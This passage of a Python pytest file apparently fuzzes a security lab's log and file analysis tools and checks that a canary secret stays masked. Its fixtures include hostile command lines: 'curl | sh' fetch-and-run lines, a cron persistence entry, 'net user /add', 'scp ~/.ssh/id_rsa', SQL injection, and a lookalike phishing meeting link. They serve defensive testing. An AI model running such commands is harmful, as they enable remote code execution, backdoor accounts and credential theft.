"""예제를 무작위로 망가뜨려 넣어도 오류 없이 답하고, 비밀 값은 끝까지 가리는지 본다."""

import base64
import json
import random
import subprocess
import sys

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab import applink_tool, apk_tool, env_tool, git_log, hwp_tool, ics_tool, ignore_tool, left_tool, lnk_tool, profile_tool, source_tool, har_tool, note_tool, scope_tool, signed_tool, browser_tool, phone_tool, remote_tool, setfile_tool, sms_tool, sourcemap_tool, vault_tool, wallet_tool, macro_tool, qr_tool, release_tool, reply_tool, case_study108, sealed_tool, mailrules_tool, signin_log, cache_tool, csp_log, https_tool, mime_tool, referrer_tool, frame_tool, hashes_tool, filename_tool, route_tool, param_tool, pdf_tool, number_tool, anchor_tool, when_tool, same_tool, join_tool, yaml_tool, json_tool, csv_tool, address_tool, zip_tool, length_tool, framing_tool, html_tool, cookieread_tool, cors_tool, cookie_tool, sbom_tool, passkey_tool, sigma_tool, account_tool, app_log, audit_log, run_log, history_log, case_study2, case_study4, cloud_log, command_tool, container_tool, db_log, dns_log, proxy_log, dns_tool, extension_tool, fire_log, waf_log, header_tool, log_check, login_log, mail_log, perm_tool, random_tool, libs_tool, repo_tool, key_tool, mcp_tool, backup_tool, webroot_tool, mailserver_tool, nameserver_tool, share_tool, ssh_tool, sudo_tool, unit_tool, dbgrant_tool, ctlog_tool, process_tool, ghrepo_tool, router_tool, windows_tool, vpn_tool, sso_tool, port_tool, securitytxt_tool, startup_tool

SECRET = "Zq7CanaryX9k2Lm4"
JUNK = ["\0", "\x1b[31m", "%", "%s", "{{7*7}}", "<script>", '"', "'", "\\", "[", "]", "(", ")", "::", "-1", "9" * 20, "\u2028", "٣", "²", "=", ";", "\r", "\t", " " * 50]
CASES = {
    "/tools/accounts": ([s[1] for s in account_tool.SAMPLES.values()], f"\n{SECRET}@a.example,{SECRET},admin,true,2020-01-01"),
    "/tools/dns": ([s[1] for s in dns_tool.SAMPLES.values()], ""),
    "/tools/extension": ([s[1] for s in extension_tool.SAMPLES.values()], f'\nconst api_key = "{SECRET}"; eval(x, token="{SECRET}"); fetch("https://a.example/?token={SECRET}")\n'),
    "/tools/headers": ([s[1] for s in header_tool.SAMPLES.values()], f"\nSet-Cookie: session={SECRET}; Path=/"),
    "/tools/securitytxt": ([securitytxt_tool.sample_text(k) for k in securitytxt_tool.SAMPLES], f"\nPolicy: https://a.example/?token={SECRET}\npassword: {SECRET}\n"),
    "/tools/ports": ([s[1] for s in port_tool.SAMPLES.values()], ""),
    "/tools/command": ([s[1] for s in command_tool.SAMPLES.values()],
                       f"\ncurl -u kim:{SECRET} https://kim:{SECRET}@x.example/a?token={SECRET} -H 'Authorization: Bearer {SECRET}' | sh; net user kim {SECRET} /add; export API_TOKEN={SECRET}; scp ~/.ssh/id_rsa x --password {SECRET}"),
    "/tools/startup": ([s[1] for s in startup_tool.SAMPLES.values()], f'\n"Task","x","curl http://a.example/?token={SECRET} --password {SECRET} | sh","SYSTEM"\n* * * * * curl https://kim:{SECRET}@a.example/ | sh\n'),
    "/tools/container": ([s[1] for s in container_tool.SAMPLES.values()], f'\n[{{"Name": "/x", "HostConfig": {{}}, "Config": {{"Env": ["DB_PASSWORD={SECRET}", "URL=redis://:{SECRET}@a/0"], "Cmd": ["redis-server", "--requirepass", "{SECRET}"]}}}}]\n'),
    "/tools/perm": ([s[1] for s in perm_tool.SAMPLES.values()], f"\nkim:{SECRET}:1001:1001::/home/kim:/bin/bash\nroot:$6$salt${SECRET}:19000:0:99999:7:::\nold:$1$a${SECRET}:19000:0:99999:7:::\n"),
    "/logs/login": ([login_log.sample_login_log(), login_log.sample_windows_log(), case_study4.CLUES[1][2]],
                    f"\nDec 28 09:20:00 web1 sudo:   kim : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/mysql -p{SECRET} > /etc/shadow"),
    "/logs/mail": ([mail_log.sample_mail_log()], ""),
    "/logs/history": ([history_log.sample_history()], f"\nmysql -u root -p{SECRET} shop\nexport API_TOKEN={SECRET}\ncurl -u kim:{SECRET} http://a.example/\npsql postgres://app:{SECRET}@db/app\ntool --password {SECRET}\n"),
    "/logs/run": ([run_log.sample_audit_log(), run_log.sample_windows_log()], "\n" + "\n".join(run_log.audit_rows(1799810000, 990, "www-data", ["sh", "-c", f"curl -u kim:{SECRET} http://a.example/x | sh; mysql -p{SECRET} -e x"], 5000, 1200)) + f'\n"2027-01-12T09:30:00.1234567+09:00","4688","mina","C:\\cmd.exe","C:\\net.exe","net user helper {SECRET} /add","","",""\n'),
    "/logs/signin": ([signin_log.sample_signins()], f'\n{{"userPrincipalName": "kim@corp.example", "createdDateTime": "2029-02-08T03:00:00Z", "status": {{"errorCode": 0, "additionalDetails": "password={SECRET}"}}, "ipAddress": "203.0.113.9"}}'),
    "/logs/app": ([app_log.sample_app_log()], f"\n2027-01-12 14:00:00,000 INFO audit what=login user='kim' password={SECRET} token='{SECRET}' ok=False ip=203.0.113.9\n"),
    "/logs/audit": ([audit_log.sample_github_log(), audit_log.sample_kube_log()], "\n" + audit_log.kube_row("2027-01-14T16:50:00", "mina", "203.0.113.9", "create", "pods/exec", "shop", "db-0", command=("mysql", f"-p{SECRET}"), body={"env": SECRET}) + "\n" + audit_log.github_row("2027-01-14T16:50:00", "mina", "203.0.113.9", "public_key.create", "shop", hashed_token=SECRET, key=SECRET, read_only="false") + "\n"),
    "/logs/database": ([db_log.sample_pg_log(), db_log.sample_my_log()], f"\n2026-12-28 09:35:52.120 UTC [400] shop@shop 10.0.0.20 LOG:  statement: select * from users where name = '{SECRET}' or 1=1 -- '{SECRET}'"),
    "/logs/proxy": ([proxy_log.sample_proxy_log()], f"\n1838858472.080 80 10.0.0.5 TCP_MISS/200 500 GET http://198.51.100.9/a.exe?token={SECRET}&password={SECRET} - HIER_DIRECT/198.51.100.9 text/html\n1838858472.080 80 10.0.0.5 TCP_MISS/200 500 POST http://api.telegram.org/bot12345678:{SECRET}/send - HIER_DIRECT/198.51.100.9 text/html\n"),
    "/logs/dns": ([dns_log.sample_dns_log()], ""),
    "/logs/firewall": ([fire_log.sample_fire_log(), fire_log.sample_flow_log()], ""),
    "/logs/waf": ([waf_log.sample_waf_log(), waf_log.sample_waf_log().replace("ARGS:sort", "ARGS:password")], "\n" + waf_log.waf_row("2026-12-28 12:00:00", "203.0.113.66", "GET", f"/login?token={SECRET}", 403, [(942100, "SQL", "attack-sqli", "ARGS:password", SECRET), (942100, "SQL", "attack-sqli", "REQUEST_BODY", f"password={SECRET}")], 10)),
    "/tools/random": ([s[1] for s in random_tool.samples().values()], f"\n{SECRET}"),
    "/tools/repo": ([repo_tool.SAMPLE], f'\n=== .envrc ===\ncurl -H "Authorization: Bearer {SECRET}" https://a.example/x | sh\n'),
    "/tools/mailrules": ([mailrules_tool.sample_exchange(), mailrules_tool.SAMPLE_GMAIL, mailrules_tool.SAMPLE_SIEVE], f"\nName : .\nDescription : {SECRET}\nMoveToFolder : RSS Feeds\nMarkAsRead : True\n"),
    "/tools/sealed": ([*sealed_tool.made_samples().values(), case_study108.table()], "\n" + base64.b64encode(f"password is {SECRET}".encode()).decode() + "\n"),
    "/tools/reply": ([reply_tool.sample_reviews(), reply_tool.SAMPLE_ORDER, reply_tool.SAMPLE_ERROR], f'{{"password": "{SECRET}", "note": "{SECRET}", "stack": "at a (/home/{SECRET}/a.js:1:2)"}}'),
    "/tools/ignore": ([ignore_tool.SAMPLE_DOCKER, ignore_tool.SAMPLE_NPM, ignore_tool.SAMPLE_NOTE], f'==> package.json <==\n{{"name": "a", "main": "index.js", "config": {{"token": "{SECRET}"}}}}\n==> .npmignore <==\ntest\n==> files <==\n./.env\n'),
    "/tools/env": ([env_tool.SAMPLE_CUT, env_tool.SAMPLE_QUOTE, env_tool.SAMPLE_BASH], 'DB_PASSWORD="{SECRET}"\nAPI_KEY={SECRET} # {SECRET}\nA_TOKEN={SECRET}#1 $(x)\n'.replace("{SECRET}", SECRET)),
    "/logs/git": ([git_log.sample_git()], "From https://x:{SECRET}@git.example/a\n + aaaaaaa...bbbbbbb main -> origin/main (forced update)\ncommit " + "a" * 40 + "\nauthor x <{SECRET}@a.example> 2029-01-01T00:00:00+09:00\nsign B {SECRET}\nrefs {SECRET}\nsubject 고침 password={SECRET}\n\nM\t.npmrc\n".replace("{SECRET}", SECRET)),
    "/tools/release": ([release_tool.sample_npm(), release_tool.sample_pypi()], release_tool.sample_npm().replace("sodam-dev@mail.example", SECRET + "@mail.example").replace("node lib/setup.js", "curl -H 'Authorization: Bearer " + SECRET + "' https://a.example")),
    "/tools/qr": ([qr_tool.SAMPLE_WIFI, "otpauth://totp/a:b@c.example?secret=JBSWY3DPEHPK3PXP&issuer=a", "BEGIN:VCARD FN:a TEL:1"], "otpauth://totp/a?secret=" + SECRET + "&issuer=a"),
    "/tools/macro": ([macro_tool.SAMPLE, "Sub A()\nCall Shell(\"cmd /c dir\")\nEnd Sub", "Sub AutoOpen()\nx = Replace(StrReverse(\"abc\"), \"a\", \"\")\nEnd Sub"], "Sub Workbook_Open()\nDbPassword = \"" + SECRET + "\"\nx = Chr(65) & Chr(66) & Chr(67) & \";Password=" + SECRET + "\"\nEnd Sub"),
    "/tools/shortcut": ([lnk_tool.SAMPLE_URL, base64.b64encode(lnk_tool.sample_link()).decode()], "[InternetShortcut]\nURL=https://a.example/?token=" + SECRET + "\nIconFile=\\\\a.example\\x\\b.ico"),
    "/tools/pdf": ([base64.b64encode(pdf_tool.sample_black()).decode(), base64.b64encode(pdf_tool.sample_bad()).decode()], base64.b64encode(pdf_tool.one_page(b"", root=b"/OpenAction << /S /URI /URI (https://a.example/?token=" + SECRET.encode() + b") >>")).decode()),
    "/tools/leftover": ([base64.b64encode(left_tool.sample_word()).decode(), base64.b64encode(left_tool.sample_excel()).decode()], base64.b64encode(left_tool.make_word("", who=("password=" + SECRET, ""))).decode()),
    "/tools/sources": ([source_tool.BAD, source_tool.GOOD, "[a]\nname=a\nbaseurl=http://a.example/\ngpgcheck=0\n", "[options]\nSigLevel = Never\n[core]\nServer = http://a.example/\n", "https://dl-cdn.alpinelinux.org/alpine/v3.18/main\n"],
                       f"deb [trusted=yes] http://kim:{SECRET}@a.example/x stable main\nAcquire::http::Proxy \"http://kim:{SECRET}@p.example:3128\";\n"),
    "/tools/applink": ([*(s[1] for s in applink_tool.SAMPLES.values()), '[{"relation":5,"target":[]},{"include":7},{"relation":["a"],"target":{"namespace":"web","site":"http://["}}]', '[{"include":"`x`"}]', '[{"relation":["delegate_permission/common.handle_all_urls"],"target":{"namespace":"android_app","package_name":"a","sha256_cert_fingerprints":{"a":1}},"relation_extensions":{"delegate_permission/common.handle_all_urls":{"dynamic_app_link_components":[1,{"?":5},{"/":7}]}}}]',
                        '{"applinks":{"details":{"A.b":{"paths":["NOT /a",3]}},"defaults":5}}', '{"applinks":[],"webcredentials":{"apps":"x"}}', '{"applinks":{"details":[{"appIDs":["x"],"components":{"a":1}}]}}', "[" * 5000, "{" * 5000, "<html>"],
                       applink_tool.SAMPLES["android"][1]),
    "/tools/sourcemap": ([*(s[1] for s in sourcemap_tool.SAMPLES.values()), '{"version":3,"sources":[],"mappings":""}', '{"version":3,"sources":[1,null,"a.js"],"sourcesContent":{"a":1},"mappings":"","ignoreList":["x"],"sourceRoot":5}', '{"version":3,"sections":[1,{"map":{"sections":[{"map":{"sources":["a"],"sourcesContent":[""]}}]}}],"mappings":""}',
                          "a//# sourceMappingURL=data:application/json;base64,!!!!", "a//# sourceMappingURL=data:application/json,%7B", "a\n//# sourceMappingURL=app.js.map", ")]}'\n{", "[" * 5000, "{" * 5000],
                         sourcemap_tool.made_map({"src/a.js": "const password = \"" + SECRET + "\";\n// 임시로 비밀번호는 " + SECRET + " 로 우회\nconst apiKey = '" + SECRET + "';\n"})),
    "/tools/setfile": ([*(s[1] for s in setfile_tool.SAMPLES.values()), "Windows Registry Editor Version 5.00", "REGEDIT4\n[HKLM]\n@=\n\"a\"=dword:zz\n\"b\"=hex:0,\\\n", "REGEDIT4\n[HKLM\\a]\n\"a\"=hex(2):ff,fe,00\n\"b\"=hex(4):01\n\"c\"=hex(b):\n\"d\"=hex\n[-HKCU\\b]\n\"e\"=1\n[]\n[-]",
                       "full address:s:\nscreen mode id:i:x", "full address:s:[::1]:99999\nalternate full address:s:[zz\nremoteapplicationmode:i:1\nremoteapplicationcmdline:s:%%%%", "full address:s:" + "a." * 3000 + "\nscreen mode id:i:2"],
                       "Windows Registry Editor Version 5.00\n\n[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon]\n\"DefaultPassword\"=\"" + SECRET + "\"\n\"AutoAdminLogon\"=\"1\"\n[HKEY_CURRENT_USER\\Software\\A]\n\"ApiToken\"=\"" + SECRET + "\"\n"),
    "/tools/remote": ([*(s[1] for s in remote_tool.SAMPLES.values()), "Incoming 2026-99-99, 99:99 User 1 1", "Incoming 2026-01-01, 01:01 ? ?", "Time,Id,User,Ip,Session", "Time,Id,User,Ip,Session\n,,,,\n2026-12-14T09:01:12,21,,::ffff:203.0.113.4,\n2026-13-14T09:01:12Z,1149,\\,x,y,z,w\n2026-12-14T09:01:12+99:00,25,a,fe80::1%3,1\n0001-01-01T00:00:00+14:00,25,a,1.2.3.4,1",
                       "1234567\tA\t99-99-2026 01:01:01\t\tu\tVPN\t{00000000-0000-0000-0000-000000000000}", "Incoming 0001-01-01, 00:00 User 1234567 1234567", "Incoming 9999-12-31, 23:59 Passwd 1234567 1234567"],
                      remote_tool.SAMPLES["anydesk"][1] + "   info 2026-12-09 17:41:25.627       back   2472   2496                      app.config - ad.anynet.pwd_hash=" + SECRET + "\n" + SECRET),
    "/tools/browser": ([*(s[1] for s in browser_tool.SAMPLES.values()), "{", "[]", '{"profile": 5, "extensions": []}', '{"profile": {"content_settings": {"exceptions": {"notifications": {"": 1, ",": {"setting": 1}, "https://[::1]:443,*": {"setting": 1, "last_modified": 5, "expiration": {}}, "*,*": {"setting": 1}}, "geolocation": [1]}}, "default_content_setting_values": []}, "session": {"restore_on_startup": 4, "startup_urls": [1, "https://[x/"]}, "homepage": 3, "homepage_is_newtabpage": false, "proxy": {"mode": "fixed_servers", "server": []}, "default_search_provider_data": {"template_url_data": {"url": {}}}}',
                        '{"extensions": {"settings": {"' + "a" * 32 + '": {"location": 4, "manifest": {"name": 3, "update_url": 5}, "active_permissions": {"explicit_host": [1], "scriptable_host": 4}}, "' + "b" * 32 + '": 7}}}', "[" * 5000],
                       browser_tool.prefs(extensions=[("a" * 32, {"location": 4, "path": SECRET, "manifest": {"key": SECRET, "version": SECRET}})], homepage="https://a.example/?token=" + SECRET, homepage_is_newtabpage=False, account_info=[{"email": SECRET, "full_name": SECRET}], proxy={"mode": "fixed_servers", "server": SECRET}, session={"restore_on_startup": 4, "startup_urls": ["https://u:" + SECRET + "@b.example/" + SECRET]})),
    "/tools/phone": ([*(s[1] for s in phone_tool.SAMPLES.values()), "Packages:\n  Package [a.b] (1):\n    flags=[\n    User 0:\n    runtime permissions:\n      x: granted=true", "package:a.b  installer=\npackage:=\npackage:a.b installer=a.b", "enabled_accessibility_services=a.b/:::/", "Device Owner:\nComponentInfo{", "Enabled Device Admins (User 0):\n:\n/:\na.b/c:", "_id:1 name:http_proxy pkg:a value:", "Activity Resolver Table:\n1 a.b/c\nPackages:\nPackage [a.b] (1):\ninstallerPackageName=a.b"],
                     f"http_proxy={SECRET}:80\nandroid_id={SECRET}\ndefault_input_method={SECRET}\nsms_default_application={SECRET}\nenabled_accessibility_services=a.b.example/.{SECRET}\nPackages:\n  Package [a.b.example] (5de2c5f):\n    versionName={SECRET}\n    codePath=/data/{SECRET}\n    installerPackageName={SECRET}\n    initiatingPackageName={SECRET}\n    firstInstallTime={SECRET}\n    requested permissions:\n      {SECRET}\n"),
    "/tools/wallet": ([*(s[1] for s in wallet_tool.SAMPLES.values()), '{"primaryType": "Permit", "domain": {"chainId": [1]}, "message": {"spender": 3, "value": "x", "deadline": {}}, "types": {"Permit": 5}}', '{"primaryType": "A", "domain": {}, "message": {"a": {}}, "types": {"A": [{"name": "a", "type": "A"}]}}', '{"to": 5, "data": "0x095ea7b3", "value": "zz"}',
                      '{"primaryType": "PermitBatch", "domain": {}, "message": {"details": [1, null, {"token": []}], "spender": "0x"}}', '{"primaryType": "O", "domain": {}, "message": {"offer": [3], "consideration": [null, {"recipient": 4}], "endTime": "9e9"}}', '{"calls": [1, {"to": 3}]}', '{"authorizationList": [1, {}]}', '{"method": "personal_sign", "params": [1, []]}', "0x" + "ff" * 36, "0xac9650d8" + "f" * 128],
                     '{"primaryType": "' + SECRET + '", "domain": {"name": "' + SECRET + '", "chainId": 1}, "message": {"spender": "' + SECRET + '", "' + SECRET + '": "' + SECRET + '"}, "types": {}}'),
    "/tools/scope": ([*(s[1] for s in scope_tool.SAMPLES.values()), '{"value": [1, {"scope": 3}, {"scope": "Mail.Read", "consentType": 5}], "ConsentType": "Principal"}', "Scope :\nConsentType : Principal", "https://a.example/authorize?scope=%ff%00&access_type=offline", "X-OAuth-Scopes:", "[[[[" * 500 + "ConsentType", ".default admin.: Mail."],
                     f"Mail.Read {SECRET} offline_access repo client_secret={SECRET}"),
    "/tools/notebook": ([note_tool.sample_book(), note_tool.sample_postman(), '{"cells": 1, "nbformat": 4}', '{"cells": [1, {"source": 3, "outputs": [2, {"data": 5, "text": [1]}], "metadata": 7}], "nbformat": 4}', '{"info": {}, "item": [1, {"request": 5, "response": [3]}, {"item": [{"request": {"url": 3, "header": [1], "auth": {"a": 1}, "body": {"raw": 3}}}]}]}', '{"_postman_variable_scope": "e", "values": [1, {"key": 3, "value": null}]}'],
                        '{"nbformat": 4, "cells": [{"cell_type": "code", "source": ["password = \\"' + SECRET + '\\""], "outputs": [{"text": ["TOKEN=' + SECRET + '"]}]}]}'),
    "/tools/sms": (["[Web발신]", "[Web발신]\n[국제발신]\n" * 30, "가나다라마 http://[x/ http://" + "a." * 200 + "kr", *[t for _n, t in sms_tool.SAMPLES.values()]],
                   f"[Web발신] 택배 주소 확인 http://a.example/{SECRET}?t={SECRET} 비밀번호: {SECRET}"),
    "/tools/signedurl": ([signed_tool.sample_signed(), signed_tool.sample_signed(True), "https://a.example/x?sv=1&sig=1&sp=r&se=9999-99-99&sr=b", "https://a.example/?X-Amz-Signature=1&X-Amz-Date=x&X-Amz-Expires=99999999999", "https://a.example/?Key-Pair-Id=1&Signature=1&Policy=eyJTdGF0ZW1lbnQiOltdfQ__"],
                         f"https://box.s3.amazonaws.com/a.pdf?X-Amz-Date=20261227T000000Z&X-Amz-Expires=600&X-Amz-Credential=AKIA{SECRET}/1&X-Amz-Security-Token={SECRET}&X-Amz-Signature={SECRET}"),
    "/tools/har": ([har_tool.sample_har(), har_tool.sample_har(True), '{"log": {"entries": [1, null, {"request": 3, "response": []}, {"request": {"url": 5, "headers": {"a": 1}, "postData": {"text": 4, "params": [1]}}, "response": {"content": {"text": [], "encoding": "base64"}}}]}}', '{"log": {"entries": []}}'],
                   har_tool.har_text([har_tool.entry("2026-12-20T10:00:00Z", "POST", f"https://kim:{SECRET}@a.example/x?token={SECRET}", [("x-api-key", SECRET)], ("application/json", f'{{"password": "{SECRET}"}}'))])),
    "/tools/vault": ([vault_tool.sample_vault(), vault_tool.sample_vault(True), '{"encrypted": false, "folders": [], "items": [{"type": 1, "name": "a", "login": {"username": "b", "password": "c", "totp": "d", "uris": [{"uri": "https://a.example"}]}}]}',
                       "<KeePassFile><Root><Group><Entry><String><Key>Password</Key><Value>a</Value></String></Entry></Group></Root></KeePassFile>"],
                     f"name,url,username,password,note\na,https://a.example/?token={SECRET},token={SECRET},{SECRET},password {SECRET}\npassword={SECRET},,b,{SECRET},c\n"),
    "/tools/profile": ([profile_tool.sample_bad().decode(), profile_tool.sample_good().decode()], profile_tool.make_profile([profile_tool.part("wifi.managed", "password=" + SECRET, SSID_STR="a", Password=SECRET, ProxyServer="token=" + SECRET), profile_tool.part("vpn.managed", IPSec={"SharedSecret": SECRET.encode(), "RemoteAddress": "a.example"}), profile_tool.part("webClip.managed", URL="https://a.example/?token=" + SECRET)], "a").decode()),
    "/tools/apk": ([base64.b64encode(apk_tool.sample_bad()).decode(), base64.b64encode(apk_tool.sample_good()).decode()], base64.b64encode(apk_tool.make_apk("a.b", "password=" + SECRET, ("INTERNET", "RECEIVE_SMS"), (apk_tool.OPEN,), "password=" + SECRET, version="token=" + SECRET)).decode()),
    "/tools/hangul": ([base64.b64encode(hwp_tool.sample_send()).decode(), base64.b64encode(hwp_tool.sample_get()).decode()], base64.b64encode(hwp_tool.make_paper(hwp_tool.line(hwp_tool.memo("다온", "2029", "password=" + SECRET) + hwp_tool.link("https://a.example/?token=" + SECRET, "x")), preview="비밀번호가 바뀌었습니다: " + SECRET, who="password=" + SECRET)).decode()),
    "/tools/invite": ([ics_tool.SAMPLE_PAY, ics_tool.SAMPLE_MEET], f"BEGIN:VCALENDAR\nBEGIN:VEVENT\nSUMMARY:회의\nDESCRIPTION:Zoom 참여: https://zoom.us.evil.example/j/1?pwd={SECRET}\nEND:VEVENT\nEND:VCALENDAR"),
    "/tools/vpn": ([vpn_tool.sample_wg(), vpn_tool.SAMPLE_OVPN], f"\n<key>\n-----BEGIN PRIVATE KEY-----\n{SECRET}\n-----END PRIVATE KEY-----\n</key>\n<auth-user-pass>\nkim\n{SECRET}\n</auth-user-pass>\n"),
    "/tools/dbgrant": ([dbgrant_tool.sample_dbgrant()], f"\nGRANT USAGE ON *.* TO `kim`@`%` IDENTIFIED BY PASSWORD '{SECRET}'\n"),
    "/tools/ghrepo": ([ghrepo_tool.sample_ghrepo()], f'\n[{{"type":"Repository","id":1,"active":true,"events":["push"],"config":{{"url":"http://a:{SECRET}@x.example/{SECRET}?k={SECRET}"}}}}]\n'),
    "/tools/ctlog": ([ctlog_tool.sample_ctlog()], f'\n[{{"issuer_name":"O=x","name_value":"kim:{SECRET}@a.example","not_before":"2026-01-01T00:00:00","serial_number":"{SECRET}"}}]\n'),
    "/logs/csp": ([csp_log.sample_csp_log()], "\n" + csp_log.row(f"https://shop.example/a?token={SECRET}&password={SECRET}", "script-src", f"https://kim:{SECRET}@x.example/a.js?token={SECRET}", sample=f"password={SECRET}") + "\n"),
    "/tools/hashes": ([hashes_tool.sample_hashes(), "id,password\n1,\"" + "a," * 4000, "insert into u (password) values " + "(" * 9000, "insert into u (password) values ('" + "\\\\'" * 4000, "$argon2id$v=" + "9" * 9000 + "$$$", "scrypt:999999999:999:999$a$" + "0a" * 32 + "\nkim:$scrypt$ln=99,r=8,p=1$a$b", "AQ" + "/" * 82 + "\nAQ" + "A" * 82, "a:" * 9000], f"Cookie: session={SECRET}; password={SECRET}; a=\"password={SECRET}\"; session=2; user[password]={SECRET}; j=j:{{\"password\":\"{SECRET}\"}}"),
    "/tools/cookieread": ([cookieread_tool.SAMPLE, "Cookie: ;", "=", "a=\"" + "\\\\" * 4000, "a[" * 4000 + "=1", "a" + "[b]" * 3000 + "=1", "r=j:" + "[" * 9000, "a=1;" * 4500, "Cookie: a=%" + "%f" * 4000, "a=\\xff\\x00\\r\\n", "\\xe2\\x80\\x80" * 1500 + "=1", "한글=값"], f"Cookie: session={SECRET}; password={SECRET}; a=\"password={SECRET}\"; session=2; user[password]={SECRET}; j=j:{{\"password\":\"{SECRET}\"}}"),
    "/tools/html": ([html_tool.SAMPLE, "<", "</", "<!--", "<![CDATA[", "<" * 9000, "<svg>" * 3000, "<b " + "a=" * 6000, "&#" + "9" * 5000 + ";", "&" * 9000, "<script><!--<script>" * 700, "<?xml <?php (((", "<iframe srcdoc=\"" + "&lt;iframe srcdoc=" * 900 + "\">", "<p>\0</p>", "한글"], f"<b title=\"password={SECRET}\" onclick=a()>password={SECRET}</b>"),
    "/tools/framing": ([framing_tool.SAMPLE, "GET / HTTP/1.1", "GET / HTTP/1.1\n\n\n\n", "POST /a HTTP/1.1\nHost: x\nTransfer-Encoding: chunked\n\n" + "f" * 5000, "POST /a HTTP/1.1\nContent-Length: " + "9" * 5000 + "\n\n", "GET /\\x00 HTTP/1.1\n" + ": a\n" * 900, "POST /a HTTP/1.1\nTransfer-Encoding: chunked\n\n" + "1\na\n" * 2000, "한글"], f"POST /login?password={SECRET} HTTP/1.1\nHost: x\nContent-Length: 5\nTransfer-Encoding: chunked\n\n0\n\npassword={SECRET}"),
    "/tools/length": ([length_tool.SAMPLE, "칸: 0\na", "칸: 9999\n가", "비밀번호:", "bcrypt: " + "가" * 900, "a\u0301" * 900, "칸: 3\n" + "ab\n" * 28, "\u200d" * 1500, "한글"], f"칸: 9\nhello\n비밀번호: {SECRET}\nbcrypt: {SECRET}"),
    "/tools/zip": ([zip_tool.SAMPLE, "UEsD", "UEsDBA==", "UEsFBg==" , "=" * 500, "UEsD" + "A" * 4000, "UEsF" + "BgAA" * 40, zip_tool.SAMPLE[:200], zip_tool.SAMPLE[:-20], "한글"], zip_tool.base64.b64encode(zip_tool.pack_zip([("a.txt", f"password={SECRET}"), ("a.txt", f"password = {SECRET}")])).decode()),
    "/tools/address": ([address_tool.SAMPLE, "@", "(" * 400 + "@", "\"" * 401 + "@a", "<" * 400 + "a@b" + ">" * 99, "a@" * 200, "도메인: a.example\n@", ":" * 400 + "@", "a:" * 200 + "@b;", "[@\\", "=?utf-8?q?=40?=@a", "a@b\x00"], f"password={SECRET}@haneul.example\n도메인: haneul.example"),
    "/tools/csv": ([csv_tool.SAMPLE, ",", "a,b\r\r\n\n\r,", "\"" * 3001 + ",", "a,\"b", "\ufeff\"a\",b\nc", ";;;\n|||", ",\n" * 499, "\\\",\"\\", "a\x00,b"], f"name,password\na,{SECRET}\nb,password={SECRET}\nc,\"{SECRET}\\\",1"),
    "/tools/json": ([json_tool.SAMPLE, "[" * 5000, "{\"a\": " + "9" * 5000 + "}", "[\"\\ud800\", \"\\u", "{\"\": 1e99999, \"\": -0}", "/* [", "[;,;]", "{a:1,b=>2;}", "[\"\\ud800가나다\"]"], f"{{\"password\": \"{SECRET}\", \"password\": \"{SECRET}2\", \"note\": \"password={SECRET}\"}}"),
    "/tools/yaml": ([yaml_tool.SAMPLE, "a: " + "9" * 5000, "- - - a: 010\n- b", "a: 1:" + "59:" * 200 + "1", "a: 0000-00-00\nb: 9999-12-31\nc: 0001-1-1", "a: ٣\nb: 1e99999\nc: 0x" + "f" * 400, "? a\n: b\nk: |\n  x"], f"debug: no\npassword: {SECRET}\nurl: password={SECRET}"),
    "/tools/join": ([join_tool.SAMPLE, "/a\n" + "../" * 100, "files\na", "C:\\\n\\\\?\\C:\\x", "/\n~", "/a\n~root/../..", "C:/\nC:", "/a\n" + "\\" * 300], f"/srv\n../password={SECRET}"),
    "/tools/same": ([same_tool.SAMPLE, "a\nb\nc", "\\ud800\na", "true\n\\u0000", "0\n" + "9" * 200, "-999999999999999\n1e999", "\\uffff\nﷺ"], f"password={SECRET}\npassword={SECRET.upper()}"),
    "/tools/when": ([when_tool.SAMPLE, "2028-11-20T", "9999-99-99", "2028-00-00 24:60:60-23:59", "9000-12-31 24:00", "9" * 13, "2028-11-20T00:00:00.1234567890"], f"2028-11-20\npassword={SECRET}"),
    "/tools/anchor": ([anchor_tool.SAMPLE, "/((((a/\nb", "(a+)+$\naaaa", "/^" + "[a-z]?" * 49 + "$/i\n" + "a" * 200, "/a/zz\na"], "/^password={SECRET}$/\npassword={SECRET}".replace("{SECRET}", SECRET)),
    "/tools/number": ([number_tool.SAMPLE, "9" * 500, "1e99999\n-0\n\0\n²"], "password={SECRET}\n1e9".replace("{SECRET}", SECRET)),
    "/tools/params": ([param_tool.SAMPLE, "a[b][]=1&a=2&a[25]=3&%zz=;", '{"a": {"$ne": [1, 2]}, "A": NaN, "a": 99999999999999999999}'], "POST /a?token={SECRET}&token=1 HTTP/1.1\n\npassword={SECRET}&password[$ne]={SECRET}&api_key={SECRET};b".replace("{SECRET}", SECRET)),
    "/tools/route": ([route_tool.SAMPLE, "GET /a HTTP/1.1\n<Location \"/admin\">\nRequire all denied\n</Location>\nProxyPass / http://a/\n"], "GET /Admin?token={SECRET} HTTP/1.1\n\nserver {\n  set $key {SECRET};\n  location /admin { deny all; }\n  location / { proxy_pass http://u:{SECRET}@a; }\n}\n".replace("{SECRET}", SECRET)),
    "/tools/filename": ([filename_tool.SAMPLE], "Content-Disposition: form-data; name=\"password\"\n\n{SECRET}\nContent-Disposition: form-data; name=\"f\"; filename=\"a.php.jpg\"\nContent-Type: image/jpeg\n\n{SECRET}\n".replace("{SECRET}", SECRET)),
    "/tools/frame": ([frame_tool.SAMPLE], "GET /reset/{SECRET}?token={SECRET} HTTP/1.1\nHost: a.example\n\nHTTP/1.1 200 OK\nPermissions-Policy: camera=*\n\n<iframe src=\"https://b.example/{SECRET}?k={SECRET}\" allow=\"camera *\"></iframe><iframe srcdoc=\"{SECRET}\"></iframe>".replace("{SECRET}", SECRET)),
    "/tools/referrer": ([referrer_tool.SAMPLE], "GET /reset/{SECRET}?token={SECRET} HTTP/1.1\nHost: a.example\nReferrer-Policy: unsafe-url\n\nHTTP/1.1 200 OK\n\n<img src=\"https://b.example/{SECRET}?k={SECRET}\"><a href=\"https://c.example/\" referrerpolicy=\"unsafe-url\">".replace("{SECRET}", SECRET)),
    "/tools/mime": ([mime_tool.SAMPLE], "GET /files/1?token={SECRET} HTTP/1.1\nCookie: sid={SECRET}\n\nHTTP/1.1 200 OK\nSet-Cookie: sid={SECRET}\n\n<script>{SECRET}</script>".replace("{SECRET}", SECRET)),
